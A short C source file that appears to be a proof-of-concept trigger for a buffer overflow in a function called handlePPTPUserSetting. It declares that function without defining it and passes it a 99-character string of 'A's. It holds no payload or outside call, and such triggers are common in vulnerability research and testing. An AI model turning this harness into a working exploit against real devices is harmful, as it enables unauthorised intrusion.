#include <stdio.h>
#include <string.h>
#include <stdlib.h>

void handlePPTPUserSetting(char *input); // Declaration of the vulnerable function

int main() {
    char exploit_input[100];
    memset(exploit_input, 'A', 99);
    exploit_input[99] = '\0'; // Null-terminate

    handlePPTPUserSetting(exploit_input); // Triggering the vulnerability
    return 0;
}
